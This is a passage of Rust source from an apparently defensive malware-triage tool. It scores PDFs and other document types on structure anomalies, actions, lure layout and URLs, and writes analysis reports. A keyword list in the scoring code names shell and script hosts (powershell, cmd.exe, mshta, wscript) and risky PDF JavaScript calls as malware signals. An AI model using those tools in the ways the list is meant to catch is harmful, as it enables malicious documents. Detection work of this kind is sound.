        text.len() - (pos + 5) // "%%EOF" is 5 chars
    } else {
        0
    };

    // Several `%%EOF` markers are no anomaly: a file that was saved again after a change, or
    // that is laid out for reading over a network, has more than one. Of 10,705 ordinary PDFs
    // of two public sets 78% have several, and of 2,500 malicious ones 2%. The number stays
    // in the report as `eof_count`
    let mut anomalies = Vec::new();
    // A file of version 1.5 or later may keep its table of objects in a stream, and then
    // has neither word
    let table_in_stream = Regex::new(r"/Type\s*/XRef\b").unwrap().is_match(&text);
    if xref_count == 0 && trailer_count == 0 && !table_in_stream {
        anomalies.push("no_plain_xref_or_trailer_found".to_string());
    }
    if !startxref_values.is_empty() {
        let file_len = data.len() as i64;
        let out_of_range: Vec<&i64> = startxref_values
            .iter()
            .filter(|&&v| v < 0 || v >= file_len)
            .collect();
        if !out_of_range.is_empty() {
            anomalies.push("startxref_out_of_range".to_string());
        }
    }
    if trailing_bytes_after_last_eof > 32 {
        anomalies.push("data_after_last_eof".to_string());
    }

    RawStructure {
        xref_count,
        trailer_count,
        startxref_count: startxref_values.len(),
        startxref_values: startxref_values.iter().take(10).copied().collect(),
        eof_count,
        trailing_bytes_after_last_eof,
        anomalies,
    }
}

fn exploit_signal_summary(features: &Features) -> ExploitSignals {
    let mut findings = Vec::new();

    let stream_count = features
        .pdfid_meta_counts
        .get("stream")
        .copied()
        .unwrap_or(0);
    let objstm_count = features.objstm_ids.len() as f64;
    let objstm_density = if stream_count > 0 {
        objstm_count / stream_count as f64
    } else {
        0.0
    };

    if !features.suspicious_filter_chains.is_empty() {
        findings.push(format!(
            "suspicious_filter_chains:{}",
            features.suspicious_filter_chains.len()
        ));
    }
    if !features.action_dictionary_anomalies.is_empty() {
        findings.push(format!(
            "action_dictionary_anomalies:{}",
            features.action_dictionary_anomalies.len()
        ));
    }
    if !features.raw_structure.anomalies.is_empty() {
        findings.push(format!(
            "raw_structure_anomalies:{}",
            features.raw_structure.anomalies.len()
        ));
    }
    if objstm_density >= 0.4 && stream_count >= 5 {
        findings.push(format!("high_objstm_density:{:.2}", objstm_density));
    }

    ExploitSignals {
        objstm_density: (objstm_density * 10000.0).round() / 10000.0,
        stream_count,
        findings,
    }
}

// ---- Risk Scoring ----

/// What one, two, three and four signs of a lure add to the score of a PDF: little for one,
/// which ordinary documents have, and enough for medium from two on.
const LURE_WEIGHTS: [i64; 4] = [2, 5, 8, 11];

fn score_risk(features: &Features) -> Triage {
    let mut score: i64 = 0;
    let mut reasons: Vec<String> = Vec::new();

    let counts = &features.pdfid_counts;

    // An action on open that can do nothing but show a place in the file or follow a link:
    // many ordinary files have one, to open at a page or with a zoom
    let acts = |name: &str| counts.get(name).copied().unwrap_or(0) > 0;
    let only_shows = !acts("/JavaScript")
        && !acts("/JS")
        && !acts("/Launch")
        && !acts("/EmbeddedFile")
        && !acts("/RichMedia")
        && !acts("/XFA")
        && features.pdfid_hidden_counts.is_empty()
        && features.encryption.as_ref().is_none_or(|kept| kept.opened)
        && features
            .action_types
            .keys()
            .all(|action| matches!(action.as_str(), "URI" | "Named"));
    let on_open = match only_shows {
        // Of the ordinary PDFs of two public sets 861 have such an action, and of those that
        // do harm 65: it is named and adds nothing
        true => (
            0,
            "Automatic action on open, in a file without scripts, programs to start or files to save",
        ),
        // A script that runs when the file is opened, with no act of the reader
        false if acts("/JavaScript") || acts("/JS") => (6, "Automatic action on open"),
        false => (4, "Automatic action on open"),
    };
    let keyword_checks: &[(&str, i64, &str)] = &[
        // That a file has JavaScript is counted once. Forms have scripts for their fields;
        // what a script does and whether it hides its code is scored where the script is read
        ("/JavaScript", 5, "Embedded JavaScript present"),
        ("/JS", 0, "JavaScript object present"),
        ("/OpenAction", on_open.0, on_open.1),
        ("/AA", 1, "Additional actions present"),
        ("/Launch", 6, "Launch action present"),
        ("/EmbeddedFile", 2, "Embedded file present"),
        (
            "/JBIG2Decode",
            0,
            "JBIG2 decode present (historically abused)",
        ),
        ("/RichMedia", 3, "Rich media present"),
        ("/XFA", 8, "XFA present"),
    ];
    for (keyword, weight, reason) in keyword_checks {
        if counts.get(*keyword).copied().unwrap_or(0) > 0 {
            score += weight;
            reasons.push(reason.to_string());
        }
    }

    // The number of links adds nothing: of the ordinary PDFs of two public sets 73% have
    // links, and of the malicious ones 14%. What a link leads to, and where it lies on the
    // page, is scored below

    // A file that is made like a lure: one or two pages that are little more than a link.
    // One sign alone is found in ordinary documents, two together in almost none
    let signs = lure::signs(&features.layout);
    if !signs.is_empty() {
        score += LURE_WEIGHTS[signs.len().min(LURE_WEIGHTS.len()) - 1];
        reasons.push(format!(
            "The file is made like a lure, {} of 4 signs: {}",
            signs.len(),
            signs.join("; ")
        ));
    } else if !features.click_targets.is_empty() {
        // A link over a picture or over much of a page, in a longer document
        score += 2;
        reasons.push(format!(
            "A link lies over a picture or covers much of a page: {}",
            features.click_targets[0].url
        ));
    }
    if lure::is_search_bait(&features.layout) {
        score += 5;
        reasons.push(format!(
            "The first page is a bait with a link, and {} links lead to PDF files on {} sites, as in files that are made to be found by search engines",
            features.layout.pdf_links, features.layout.pdf_link_hosts
        ));
    }

    // Unreferenced objects
    if features.unreferenced_object_count >= 10 {
        // Named, and not counted: more ordinary files than harmful ones have them
        reasons.push(format!(
            "High number of unreferenced objects ({})",
            features.unreferenced_object_count
        ));
    }

    // High entropy adds nothing: a file with compressed pictures has it

    // Suspicious domains
    for domain in &features.domains {
        if looks_suspicious_domain(domain) {
            score += 2;
            reasons.push(format!("Suspicious domain pattern: {}", domain));
        }
    }

    // Action types with per-type weights
    let action_weights: &[(&str, i64)] = &[
        ("JavaScript", 0),
        ("Launch", 6),
        ("SubmitForm", 4),
        ("ImportData", 4),
        ("GoToR", 3),
        ("GoToE", 3),
        ("Rendition", 3),
        ("ResetForm", 2),
        ("Hide", 2),
        ("Named", 1),
        ("URI", 0),
    ];
    for (action, weight) in action_weights {
        let count = features.action_types.get(*action).copied().unwrap_or(0);
        if count > 0 && *weight > 0 {
            score += count.min(4) * weight;
            reasons.push(format!("Action type present: {} ({})", action, count));
        }
    }

    // High-signal decoded stream keywords
    let high_signal: BTreeSet<&str> = [
        "app.launchurl",
        "this.submitform",
        "util.printf",
        "exportdataobject",
        "importdataobject",
        "powershell",
        "cmd.exe",
        "wscript",
        "mshta",
    ]
    .iter()
    .copied()
    .collect();
    for (key, &count) in &features.decoded_stream_keyword_hits {
        if high_signal.contains(key.as_str()) {
            score += count.min(3) * 2;
            reasons.push(format!(
                "Suspicious decoded stream keyword: {} ({})",
                key, count
            ));
        }
    }

    // URL risk indicators
    if let Some((weight, reason)) = url_risk_score(&features.url_risks, features.urls.len()) {
        score += weight;
        reasons.push(reason);
    }

    // Suspicious filter chains
    if !features.suspicious_filter_chains.is_empty() {
        score += (features.suspicious_filter_chains.len() as i64 * 2).min(6);
        reasons.push(format!(
            "Suspicious filter chain usage ({})",
            features.suspicious_filter_chains.len()
        ));
    }

    // Action dictionary anomalies
    if !features.action_dictionary_anomalies.is_empty() {
        score += (features.action_dictionary_anomalies.len() as i64 * 2).min(6);
        reasons.push(format!(
            "Action dictionary anomalies ({})",
            features.action_dictionary_anomalies.len()
        ));
    }

    // Raw structure anomalies
    if !features.raw_structure.anomalies.is_empty() {
        score += (features.raw_structure.anomalies.len() as i64 * 2 + 6).min(10);
        reasons.push(format!(
            "Raw structure anomalies ({})",
            features.raw_structure.anomalies.len()
        ));
    }

    // High ObjStm density
    if features.exploit_signals.objstm_density >= 0.4 {
        // Named, and not counted: files that were saved compactly have it
        reasons.push("High object-stream density".to_string());
    }

    let severity = if score >= 10 {
        "high"
    } else if score >= 5 {
        "medium"
    } else if score >= 1 {
        "low"
    } else {
        "informational"
    };

    reasons.sort();
    reasons.dedup();

    Triage {
        score,
        severity: severity.to_string(),
        reasons,
        attack: Vec::new(),
    }
}

// ---- Report Writing ----

/// Adds the techniques of ATT&CK and the properties of the file to a text report.
fn attack_and_properties(
    lines: &mut Vec<String>,
    report: &Report,
    properties: &BTreeMap<String, String>,
) {
    if !report.triage.attack.is_empty() {
        lines.push("MITRE ATT&CK Techniques".into());
        lines.push("-----------------------".into());
        for technique in &report.triage.attack {
            lines.push(format!("{} {}", technique.id, technique.name));
        }
        lines.push(String::new());
    }
    if !properties.is_empty() {
        lines.push("Properties (as the file states them)".into());
        lines.push("------------------------------------".into());
        for (name, value) in properties {
            lines.push(format!("{name}: {value}"));
        }
        lines.push(String::new());
    }
}

fn write_text_report(path: &Path, report: &Report) {
    let Some(features) = &report.features else {
        return write_document_text_report(path, report);
    };
    let mut lines: Vec<String> = Vec::new();
    lines.push("PDF Malware Analysis Report".into());
    lines.push("=".repeat(28));
    lines.push(String::new());
    lines.push(format!("Generated UTC: {}", report.generated_utc));
    lines.push(format!("Target: {}", report.metadata.path));
    lines.push(format!("Size: {} bytes", report.metadata.size_bytes));
    lines.push(String::new());
    lines.push("Hashes".into());
    lines.push("------".into());
    for (h, v) in &report.metadata.hashes {
        lines.push(format!("{}: {}", h, v));
    }
    lines.push(String::new());
    lines.push("Risk Assessment".into());
    lines.push("---------------".into());
    lines.push(format!("Severity: {}", report.triage.severity));
    lines.push(format!("Score: {}", report.triage.score));
    if !report.triage.reasons.is_empty() {
        lines.push("Reasons:".into());
        for r in &report.triage.reasons {
            lines.push(format!("- {}", r));
        }
    }
    lines.push(String::new());
    attack_and_properties(&mut lines, report, &features.properties);

    lines.push("Indicators".into());
    lines.push("----------".into());
    lines.push(format!("URLs ({}):", features.urls.len()));
    for u in &features.urls {
        lines.push(format!("- {}", u));
    }
    lines.push(format!("Domains ({}):", features.domains.len()));
    for d in &features.domains {
        lines.push(format!("- {}", d));
    }
    lines.push(String::new());

    let layout = &features.layout;
    if layout.links > 0 {
        lines.push("Pages And Links".into());
        lines.push("---------------".into());
        lines.push(format!(
            "- {} page(s), {} link(s) out of the file to {} host(s)",
            layout.pages,
            layout.links,
            layout.link_hosts.len()
        ));
        lines.push(format!(
            "- The first pages show {} characters of text",
            layout.text_length
        ));
        if !layout.asks.is_empty() {
            lines.push(format!(
                "- The text asks the reader to act: {}",
                layout.asks.join(", ")
            ));
        }
        if layout.pdf_links > 0 {
            lines.push(format!(
                "- {} link(s) lead to PDF files on {} host(s)",
                layout.pdf_links, layout.pdf_link_hosts
            ));
        }
        lines.push(String::new());
    }

    if !features.click_targets.is_empty() {
        lines.push("Links The Reader Is Meant To Click".into());
        lines.push("----------------------------------".into());
        for target in &features.click_targets {
            lines.push(format!(
                "- {} (page object {}, {})",
                target.url, target.page, target.why
            ));
        }
        lines.push(String::new());
    }

    lines.push("Action Types".into());
    lines.push("------------".into());
    if features.action_types.is_empty() {
        lines.push("None detected".into());
    } else {
        for (action, count) in &features.action_types {
            lines.push(format!("{}: {}", action, count));
        }
    }
    lines.push(String::new());

    lines.push("Decoded Stream Keyword Hits".into());
    lines.push("--------------------------".into());
    if features.decoded_stream_keyword_hits.is_empty() {
        lines.push("None detected".into());
    } else {
        for (key, count) in &features.decoded_stream_keyword_hits {
            lines.push(format!("{}: {}", key, count));
        }
    }
    lines.push(String::new());

    lines.push("URL Risk Indicators".into());
    lines.push("-------------------".into());
    if features.url_risks.is_empty() {
        lines.push("None detected".into());
    } else {
        for (url, risks) in &features.url_risks {
            lines.push(url.clone());
            lines.push(format!("  risks: {}", risks.join(", ")));
        }
    }
    lines.push(String::new());

    lines.push("Exploit-Focused Checks".into());
    lines.push("----------------------".into());

    let raw = &features.raw_structure;
    let anomalies_str = if raw.anomalies.is_empty() {
        "none".to_string()
    } else {
        raw.anomalies.join(", ")
    };
    lines.push(format!("raw_anomalies: {}", anomalies_str));
    lines.push(format!(
        "xref_count={} trailer_count={} startxref_count={}",
        raw.xref_count, raw.trailer_count, raw.startxref_count
    ));
    lines.push(format!(
        "eof_count={} trailing_after_eof={}",
        raw.eof_count, raw.trailing_bytes_after_last_eof
    ));

    let exploit = &features.exploit_signals;
    lines.push(format!(
        "objstm_density={} stream_count={}",
        exploit.objstm_density, exploit.stream_count
    ));
    let findings_str = if exploit.findings.is_empty() {
        "none".to_string()
    } else {
        exploit.findings.join(", ")
    };
    lines.push(format!("exploit_findings: {}", findings_str));

    if !features.suspicious_filter_chains.is_empty() {
        lines.push(format!(
            "suspicious_filter_chains={}",
            features.suspicious_filter_chains.len()
        ));
    }
    if !features.action_dictionary_anomalies.is_empty() {
        lines.push(format!(
            "action_dictionary_anomalies={}",
            features.action_dictionary_anomalies.join(", ")
        ));
    }
    lines.push(String::new());

    if !features.pdfid_counts.is_empty() {
        lines.push("Keyword Counts".into());
        lines.push("--------------".into());
        for key in SUSPICIOUS_KEYWORDS {
            let val = features.pdfid_counts.get(*key).copied().unwrap_or(0);
            match features.pdfid_hidden_counts.get(*key) {
                Some(hidden) => lines.push(format!(
                    "{}: {} ({} hidden with #xx codes)",
                    key, val, hidden
                )),
                None => lines.push(format!("{}: {}", key, val)),
            }
        }
        lines.push(String::new());
    }

    if !features.entropy.is_empty() {
        lines.push("Entropy".into());
        lines.push("-------".into());
        for (k, v) in &features.entropy {
            lines.push(format!("{}: {}", k, v));
        }
        lines.push(String::new());
    }

    lines.push("Encryption".into());
    lines.push("----------".into());
    match &features.encryption {
        None => lines.push("None".into()),
        Some(encryption) => {
            let number = |value: Option<i64>| {
                value.map_or("not given".to_string(), |value| value.to_string())
            };
            lines.push(format!(
                "handler: {}",
                encryption.filter.as_deref().unwrap_or("not given")
            ));
            lines.push(format!(
                "version={} revision={} key_length={} permissions={}",
                number(encryption.version),
                number(encryption.revision),
                number(encryption.key_length),
                number(encryption.permissions)
            ));
        }
    }
    lines.push(String::new());

    if let Some(document) = &report.document {
        lines.push(format!("Embedded Files ({})", document.embedded.len()));
        lines.push("--------------".into());
        if let Some(folder) = &report.extracted_to {
            lines.push(format!("Extracted to: {folder}"));
        }
        for embedded in &document.embedded {
            lines.push(format!(
                "- {} ({}, {} bytes, sha256 {})",
                embedded.name, embedded.kind, embedded.size, embedded.sha256
            ));
        }
        for indicator in &document.indicators {
            lines.push(format!(
                "{} (found {}, weight {}): {}",
                indicator.id, indicator.count, indicator.weight, indicator.description
            ));
            for evidence in indicator.evidence.iter().filter(|text| !text.is_empty()) {
                lines.push(format!("  {evidence}"));
            }
        }
        for module in &document.macros {
            lines.push(format!("macro {} ({} bytes)", module.name, module.size));
        }
        for decoded in &document.decoded {
            let shown: String = decoded.text.chars().take(300).collect();
            lines.push(format!(
                "unpacked text ({}): {}",
                decoded.chain,
                shown.replace(['\r', '\n'], " ")
            ));
        }
        for url in &document.urls {
            lines.push(format!("url {url}"));
        }
        for note in &document.analysis_notes {
            lines.push(format!("note: {note}"));
        }
        lines.push(String::new());
    }

    if !features.analysis_notes.is_empty() {
        lines.push("Notes".into());
        lines.push("-----".into());
        for note in &features.analysis_notes {
            lines.push(format!("- {}", note));
        }
        lines.push(String::new());
    }

    lines.push("Full details are in the JSON report.".into());
    let _ = fs::write(path, lines.join("\n"));
}

/// The text report on a document that is not a PDF.
fn write_document_text_report(path: &Path, report: &Report) {
    let Some(document) = &report.document else {
        return;
    };
    let mut lines: Vec<String> = Vec::new();
    lines.push("Document Malware Analysis Report".into());
    lines.push("=".repeat(32));
    lines.push(String::new());
    lines.push(format!("Generated UTC: {}", report.generated_utc));
    lines.push(format!("Target: {}", report.metadata.path));
    lines.push(format!("Type: {}", report.file_type));
    if !document.description.is_empty() {
        lines.push(format!("Kind: {}", document.description));
    }
    if let Some(folder) = &report.extracted_to {
        lines.push(format!("Extracted to: {folder}"));
    }
    lines.push(format!("Size: {} bytes", report.metadata.size_bytes));
    lines.push(String::new());
    lines.push("Hashes".into());
    lines.push("------".into());
    for (h, v) in &report.metadata.hashes {
        lines.push(format!("{}: {}", h, v));
    }
    lines.push(String::new());

    lines.push("Risk Assessment".into());
    lines.push("---------------".into());
    lines.push(format!("Severity: {}", report.triage.severity));
    lines.push(format!("Score: {}", report.triage.score));
    if !report.triage.reasons.is_empty() {
        lines.push("Reasons:".into());
        for r in &report.triage.reasons {
            lines.push(format!("- {}", r));
        }
    }
    lines.push(String::new());
    attack_and_properties(&mut lines, report, &document.properties);

    lines.push("Indicators".into());
    lines.push("----------".into());
    if document.indicators.is_empty() {
        lines.push("None detected".into());
    }
    for indicator in &document.indicators {
        lines.push(format!(
            "{} (found {}, weight {}): {}",
            indicator.id, indicator.count, indicator.weight, indicator.description
        ));
        for evidence in &indicator.evidence {
            lines.push(format!("  - {}", evidence));
        }
    }
    lines.push(String::new());

    lines.push(format!("Embedded Files ({})", document.embedded.len()));
    lines.push("--------------".into());
    for embedded in &document.embedded {
        lines.push(format!(
            "{}: {}, {} bytes, sha256 {}",
            embedded.name, embedded.kind, embedded.size, embedded.sha256
        ));
    }
    lines.push(String::new());

    if !document.macros.is_empty() {
        lines.push(format!("Macros ({})", document.macros.len()));
        lines.push("------".into());
        for module in &document.macros {
            lines.push(format!(
                "{}: {} bytes, sha256 {}",
                module.name, module.size, module.sha256
            ));
        }
        lines.push("The source of the macros is in the JSON report.".into());
        if document
            .macros
            .iter()
            .any(|module| !module.pcode.is_empty())
        {
            lines.push(
                "The compiled form of the macros (p-code) is in the JSON report as well.".into(),
            );
        }
        lines.push(String::new());
    }

    if !document.decoded.is_empty() {
        lines.push(format!("Unpacked Text ({})", document.decoded.len()));
        lines.push("-------------".into());
        for decoded in &document.decoded {
            lines.push(format!(
                "{}: {} bytes, sha256 {}",
                decoded.chain, decoded.size, decoded.sha256
            ));
            let shown: String = decoded.text.chars().take(300).collect();
            lines.push(format!("  {}", shown.replace(['\r', '\n'], " ")));
        }
        lines.push(String::new());
    }

    lines.push(format!("URLs ({}):", document.urls.len()));
    for u in &document.urls {
        lines.push(format!("- {}", u));
    }
    lines.push(format!("Domains ({}):", document.domains.len()));
    for d in &document.domains {
        lines.push(format!("- {}", d));
    }
    lines.push(String::new());

    lines.push("URL Risk Indicators".into());
    lines.push("-------------------".into());
    if document.url_risks.is_empty() {
        lines.push("None detected".into());
    } else {
        for (url, risks) in &document.url_risks {
            lines.push(url.clone());
            lines.push(format!("  risks: {}", risks.join(", ")));
        }
    }
    lines.push(String::new());

    if !document.analysis_notes.is_empty() {
        lines.push("Notes".into());
        lines.push("-----".into());
        for note in &document.analysis_notes {
            lines.push(format!("- {}", note));
        }
        lines.push(String::new());
    }

    lines.push("Full details are in the JSON report.".into());
    let _ = fs::write(path, lines.join("\n"));
}

/// Finds the URLs in the text of a document and what is unusual about them.
fn find_urls(document: &mut document::DocumentFeatures) {
    // What is packed in the text is unpacked first, so that the URLs inside it are found
    decode::layers(document);
    // A URL ends where the markup of the document goes on, and a full stop or comma after it
    // belongs to the sentence
    let urls: BTreeSet<String> = extract_urls(&document.text)
        .iter()
        .map(|u| u.split(['\\', '{', '}', '<']).next().unwrap_or(u))
        .map(|u| u.trim_end_matches(['.', ',', ';', ':']).to_string())
        .filter(|u| domain_from_url(u).is_some())
        .collect();
    document.urls = urls.into_iter().collect();
    let domains: BTreeSet<String> = document
        .urls
        .iter()
        .filter_map(|u| domain_from_url(u))
        .collect();
    document.domains = domains.into_iter().collect();
    document.url_risks = document
        .urls
        .iter()
        .filter_map(|u| {
            let risks = assess_url_risks(u);
            (!risks.is_empty()).then(|| (u.clone(), risks))
        })
        .collect();
}

/// Scores a document that is not a PDF: each indicator adds its weight once, and URLs add as
/// they do for a PDF.
fn score_document(document: &document::DocumentFeatures) -> Triage {
    let mut score: i64 = 0;
    let mut reasons: Vec<String> = Vec::new();
    for indicator in &document.indicators {
        if indicator.weight > 0 {
            score += indicator.weight;
            reasons.push(match indicator.count {
                1 => indicator.description.clone(),
                count => format!("{} ({})", indicator.description, count),
            });
        }
    }
    for domain in &document.domains {
        if looks_suspicious_domain(domain) {
            score += 2;
            reasons.push(format!("Suspicious domain pattern: {}", domain));
        }
    }
    if let Some((weight, reason)) = url_risk_score(&document.url_risks, document.urls.len()) {
        score += weight;
        reasons.push(reason);
    }
    reasons.sort();
    reasons.dedup();
    Triage {
        score,
        severity: severity_of(score).to_string(),
        reasons,
        attack: Vec::new(),
    }
}

fn severity_of(score: i64) -> &'static str {
    if score >= 10 {
        "high"
    } else if score >= 5 {
        "medium"
    } else if score >= 1 {
        "low"
    } else {
        "informational"
    }
}

fn write_batch_text_report(path: &Path, batch_report: &BatchReport) {
    let mut lines: Vec<String> = Vec::new();
    lines.push("PDF Malware Batch Analysis Report".into());
    lines.push("=".repeat(32));
    lines.push(String::new());
    lines.push(format!("Generated UTC: {}", batch_report.generated_utc));
    lines.push(format!(
        "Target Directory: {}",
        batch_report.target_directory
    ));
    lines.push(format!(
        "Scanned PDFs: {}",
        batch_report.summary.total_files
    ));
    lines.push(format!("Errors: {}", batch_report.summary.errors));
    lines.push(String::new());
    lines.push("Severity Counts".into());
    lines.push("---------------".into());
    for (sev, count) in &batch_report.summary.severity_counts {
        lines.push(format!("{}: {}", sev, count));
    }
    lines.push(String::new());
    lines.push("Per-File Results".into());
    lines.push("----------------".into());
    for entry in &batch_report.files {
        if entry.status != "ok" {
            lines.push(format!(
                "- {}: error ({})",
                entry.relative_path,
                entry.error.as_deref().unwrap_or("unknown error")
            ));
            continue;
        }
        if let Some(ref triage) = entry.triage {
            lines.push(format!(
                "- {}: severity={} score={} urls={}",
                entry.relative_path,
                triage.severity,
                triage.score,
                entry.url_count.unwrap_or(0)
            ));
        }
    }
    if !batch_report.similar_files.is_empty() {
        lines.push(String::new());
        lines.push("Files That Have Something In Common".into());
        lines.push("-----------------------------------".into());
        for (number, group) in batch_report.similar_files.iter().enumerate() {
            lines.push(format!(
                "Group {} ({} files)",
                number + 1,
                group.files.len()
            ));
            for file in &group.files {
                let triage = batch_report
                    .files
                    .iter()
                    .find(|entry| entry.relative_path == *file)
                    .and_then(|entry| entry.triage.as_ref());
                match triage {
                    Some(triage) => lines.push(format!(
                        "  - {file}: severity={} score={}",
                        triage.severity, triage.score
                    )),
                    None => lines.push(format!("  - {file}")),
                }
            }
            for shared in group.shared.iter().take(20) {
                let value: String = shared.value.chars().take(100).collect();
                lines.push(format!(
                    "  shared by {}: {} {value}",
                    shared.files.len(),
                    shared.kind
                ));
            }
            if group.shared.len() > 20 {
                lines.push(format!(
                    "  and {} more, see the JSON report",
                    group.shared.len() - 20
                ));
            }
        }
    }
    let _ = fs::write(path, lines.join("\n"));
}

// ---- Core Analysis ----

/// The report on one PDF, and where it was saved as JSON and as text.
type Analysis = Result<(Report, PathBuf, PathBuf), String>;

/// What is kept of the report of one file while a folder is read.
struct Kept {
    triage: Triage,
    url_count: usize,
    fingerprints: Vec<similar::Fingerprint>,
    /// The lines for the CSV file of the batch. Empty when no such file was asked for.
    ioc_lines: Vec<String>,
    json_report: PathBuf,
    text_report: PathBuf,
}

fn analyze_file(pdf_path: &Path, out_dir: &Path) -> Analysis {
    let data = fs::read(pdf_path).map_err(|e| format!("cannot read the file: {e}"))?;
    if data.is_empty() {
        return Err("the file is empty".to_string());
    }
    let metadata = file_metadata(pdf_path, &data);
    // Text in UTF-16 is read as the text it is
    let data = from_utf16(&data).unwrap_or(data);

    let kind = file_kind(pdf_path, &data);
    let others = other_readings(&kind, pdf_path, &data);
    let (file_type, features, mut document, mut triage) = match kind {
        FileKind::Pdf => {
            let features = pdf_features(&data);
            let mut triage = score_risk(&features);
            // The files that are embedded in the PDF and its JavaScript, and what they add
            // to its score
            // What else the file is, is taken with what is inside the PDF
            let document =
                match others.is_empty() {
                    true => pdf_contents(&features, 0),
                    false => Some(pdf_contents(&features, 0).unwrap_or_else(|| {
                        document::DocumentFeatures {
                            description: "What else the file can be read as".to_string(),
                            ..document::DocumentFeatures::default()
                        }
                    })),
                }
                .map(|document| with_other_readings(document, others));
            if let Some(document) = &document {
                let inner = score_document(document);
                let within = match features.scripts.is_empty() {
                    true => "Embedded file",
                    false => "Inside the PDF",
                };
                triage.score += inner.score;
                // A script of an ordinary PDF sets the fields of a form and is written to be
                // read. Of 10,707 ordinary PDFs one has a script that hides its code
                let hides = document.indicators.iter().any(|indicator| {
                    indicator.id == "script_obfuscation" || indicator.id.starts_with("js_")
                });
                if hides && !features.scripts.is_empty() {
                    triage.score += 4;
                    triage
                        .reasons
                        .push("A script of the PDF hides its code".to_string());
                }
                triage.reasons.extend(
                    inner
                        .reasons
                        .iter()
                        .map(|reason| format!("{within}: {reason}")),
                );
                triage.severity = severity_of(triage.score).to_string();
            }
            ("pdf", Some(features), document, triage)
        }
        FileKind::Rtf => {
            let document = with_other_readings(rtf::examine(&data), others);
            let triage = score_document(&document);
            ("rtf", None, Some(document), triage)
        }
        FileKind::Ooxml => {
            let document = with_other_readings(ooxml::examine(&data), others);
            let triage = score_document(&document);
            ("ooxml", None, Some(document), triage)
        }
        FileKind::Ole => {
            let document = with_other_readings(ole::examine(&data), others);
            let triage = score_document(&document);
            ("ole", None, Some(document), triage)
        }
        FileKind::OneNote => {
            let document = with_other_readings(onenote::examine(&data), others);
            let triage = score_document(&document);
            ("onenote", None, Some(document), triage)
        }
        FileKind::Mime => {
            let document = with_other_readings(mime::examine(&data), others);
            let triage = score_document(&document);
            ("mime", None, Some(document), triage)
        }
        FileKind::Lnk => {
            let document = with_other_readings(lnk::examine(&data), others);
            let triage = score_document(&document);
            ("lnk", None, Some(document), triage)
        }
        FileKind::Html => {
            let document = with_other_readings(html::examine(&data), others);
            let triage = score_document(&document);
            ("html", None, Some(document), triage)
        }
        FileKind::Archive => {
            let document = with_other_readings(archive::examine(&data), others);
            let triage = score_document(&document);
            ("archive", None, Some(document), triage)
        }
        FileKind::Script => {
            let document = with_other_readings(script::examine(&data), others);
            let triage = score_document(&document);
            ("script", None, Some(document), triage)
        }
        FileKind::Other(why) => return Err(why.to_string()),
    };

    let stem = pdf_path
        .file_stem()
        .map(|s| s.to_string_lossy().to_string())
        .unwrap_or_else(|| "unknown".into());
    // The rules of the user, matched against the file and what was taken out of it
    if let Some(rules) = rules::LOADED.get() {
        let found = rule_matches(rules, &data, document.as_ref());
        if !found.is_empty() {
            let document = document.get_or_insert_with(|| document::DocumentFeatures {
                description: "Rule matches".to_string(),
                ..document::DocumentFeatures::default()
            });
            for (matched, evidence) in found {
                let id = format!("rule_{}", matched.rule);
                let mut description = format!("The rule {} matches", matched.rule);
                if !matched.tags.is_empty() {
                    description += &format!(" ({})", matched.tags.join(", "));
                }
                if !matched.description.is_empty() {
                    description += &format!(": {}", matched.description);
                }
                if !document.has(&id) && matched.weight > 0 {
                    triage.score += matched.weight;
                    triage.reasons.push(description.clone());
                }
                document.found(&id, &description, matched.weight, &evidence);
            }
            triage.reasons.sort();
            triage.reasons.dedup();
            triage.severity = severity_of(triage.score).to_string();
        }
    }
    // The techniques that the indicators stand for
    let mut techniques: BTreeSet<attack::Technique> = document
        .iter()
        .flat_map(|document| &document.indicators)
        .flat_map(|indicator| indicator.attack.iter().cloned())
        .collect();
    let has_script = features.as_ref().is_some_and(|features| {
        !features.scripts.is_empty()
            || ["/JS", "/JavaScript"]
                .iter()
                .any(|name| features.pdfid_counts.get(*name).copied().unwrap_or(0) > 0)
    });
    if has_script {
        techniques.extend(attack::technique("T1059.007"));
    }
    // A lure is there for its link to be followed
    let is_lure = features.as_ref().is_some_and(|features| {
        lure::signs(&features.layout).len() >= 2 || lure::is_search_bait(&features.layout)
    });
    if is_lure {
        techniques.extend(attack::technique("T1204.001"));
    }
    triage.attack = techniques.into_iter().collect();

    let ts = Utc::now().format("%Y%m%d_%H%M%SZ").to_string();
    let extracted_to = match &document {
        Some(document) if EXTRACT.load(std::sync::atomic::Ordering::Relaxed) => {
            extract(document, &out_dir.join(format!("{stem}_extracted_{ts}")))?
        }
        _ => None,
    };

    let fingerprints = fingerprints_of(file_type, features.as_ref(), document.as_ref());
    let report = Report {
        generated_utc: Utc::now().to_rfc3339(),
        metadata,
        file_type: file_type.to_string(),
        features,
        document,
        triage,
        extracted_to,
        fingerprints,
    };

    let json_path = out_dir.join(format!("{}_analysis_{}.json", stem, ts));
    let txt_path = out_dir.join(format!("{}_analysis_{}.txt", stem, ts));

    let json_str = serde_json::to_string_pretty(&report).map_err(|e| e.to_string())?;
    fs::write(&json_path, json_str).map_err(|e| e.to_string())?;
    write_text_report(&txt_path, &report);

    Ok((report, json_path, txt_path))
}

/// The most text of a script file that is compared with other files.
const MOST_COMPARED: usize = 1 << 20;

/// What a file can have in common with other files.
fn fingerprints_of(
    file_type: &str,
    features: Option<&Features>,
    document: Option<&document::DocumentFeatures>,
) -> Vec<similar::Fingerprint> {
    let mut material = similar::Material::default();
    if let Some(features) = features {
        material
            .urls
            .extend(features.urls.iter().map(String::as_str));
        material.properties.extend(
            features
                .properties
                .iter()
                .map(|(name, value)| (name.as_str(), value.as_str())),
        );
    }
    let mut text = "";
    if let Some(document) = document {
        material.embedded.extend(
            document
                .embedded
                .iter()
                .map(|file| (file.name.as_str(), file.size, file.sha256.as_str())),
        );
        material.code.extend(
            document
                .macros
                .iter()
                .map(|module| (module.name.as_str(), module.source.as_str())),
        );
        material.unpacked.extend(
            document
                .decoded
                .iter()
                .map(|text| (text.chain.as_str(), text.size, text.sha256.as_str())),
        );
        material
            .urls
            .extend(document.urls.iter().map(String::as_str));
        material.properties.extend(
            document
                .properties
                .iter()
                .map(|(name, value)| (name.as_str(), value.as_str())),
        );
        // A script file is its own code
        if material.code.is_empty() && matches!(file_type, "script" | "html") {
            let mut end = document.text.len().min(MOST_COMPARED);
            while !document.text.is_char_boundary(end) {
                end -= 1;
            }
            text = &document.text[..end];
        }
    }
    if !text.is_empty() {
        material.code.push(("the file", text));
    }
    similar::fingerprints(&material)
}

/// Matches the rules against the file as it is and against what was taken out of it. With
/// each match is where it was found.
fn rule_matches(
    rules: &[rules::Rule],
    data: &[u8],
